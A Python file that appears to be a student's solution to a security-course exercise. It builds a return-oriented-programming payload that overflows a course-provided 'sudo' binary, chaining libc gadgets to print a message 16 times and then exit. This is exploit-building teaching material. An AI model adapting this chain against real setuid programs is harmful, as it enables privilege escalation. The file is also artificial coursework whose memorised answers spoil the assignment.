import os
import sys
import base64
import struct
import addresses
from infosec.core import assemble
from search import GadgetSearch


PATH_TO_SUDO = './sudo'
LIBC_DUMP_PATH = './libc.bin'


def get_string(student_id):
    return ('Take me (%s) to your leader!' % student_id).encode() # Bytes representation



def get_arg() -> bytes:
    """
    This function returns the (pre-encoded) `password` argument to be sent to
    the `sudo` program.

    This data should cause the program to execute our ROP-chain for printing our
    message in a finite loop of 16 iterations. Make sure to return a `bytes` object
    and not an `str` object.

    NOTES:
    1. Make sure your loop is executed exactly 16 times.
    2. Don't write addresses of gadgets directly - use the search object to
       find the address of the gadget dynamically.
    3. Make sure to call exit() at the end of your loop (any error code will do).

    WARNINGS:
    0. Don't delete this function or change it's name/parameters - we are going
       to test it directly in our tests, without running the main() function
       below.

    Returns:
         The bytes of the password argument.
    """
    search = GadgetSearch(LIBC_DUMP_PATH)
    offset = 135
    my_string = get_string(111111111)
    to_stack = struct.pack('<II', 16, addresses.EXIT)  # Sets loop counter, and return address after loop
    
    # Calling puts()
    pop_ebp = search.find('POP ebp')
    pop_eax = search.find('POP eax') # Skips 4 bytes on the stack
    call_puts = struct.pack('<IIIII', pop_ebp, addresses.PUTS, addresses.PUTS, pop_eax, addresses.MY_ADDRESS_Q5)
    
    # Updating counter 
    mov_to_eax = search.find('MOV eax, [eax]')
    dec_cnt = search.find('DEC eax')
    pop_edx = search.find('POP edx')
    mov_to_address = search.find('MOV [edx], eax') 
    update_cnt =  struct.pack('<IIIIIII', pop_eax, addresses.COUNTER, mov_to_eax, dec_cnt, pop_edx, addresses.COUNTER, mov_to_address) 
    
    # edx := ecx
    ecx_to_eax = search.find('MOV eax, ecx')
    eax_to_edx = search.find('XCHG  edx, eax')
    ecx_to_edx = struct.pack('<II', ecx_to_eax, eax_to_edx) 
    
    load_cnt =  struct.pack('<III', pop_eax, addresses.COUNTER, mov_to_eax) # eax := cnt
    
    # Buliding condition and "jumping" according to the result 
    neg_eax = search.find('NEG eax') # Sets CF
    sbb = search.find('SBB edx, ecx') # edx := edx - (ecx + CF) -> 0 if CF is 0 and -1 otherwise
    jump_offset = addresses.EXIT_ON_STACK - addresses.JUMP_TO 
    and_eax_edx = search.find('AND eax, edx') # If edx = 0 -> eax = 0 if edx = 0xffffffff -> eax stays unchanged
    add_eax_edx = search.find('ADD eax, edx')
    eax_to_esp = search.find('XCHG esp, eax') # Swaps registers
    calc_jump_addr = struct.pack('<IIIIIIIIII',neg_eax, sbb, pop_eax, jump_offset, and_eax_edx, neg_eax, pop_edx, addresses.EXIT_ON_STACK, add_eax_edx, eax_to_esp)
    
    password = b'a'*offset + call_puts + update_cnt + ecx_to_edx + load_cnt + calc_jump_addr + to_stack  + my_string 
    return password
    raise NotImplementedError()


def main(argv):
    # WARNING: DON'T EDIT THIS FUNCTION!
    # NOTE: os.execl() accepts `bytes` as well as `str`, so we will use `bytes`.
    os.execl(PATH_TO_SUDO, PATH_TO_SUDO, base64.b64encode(get_arg()))


if __name__ == '__main__':
    main(sys.argv)
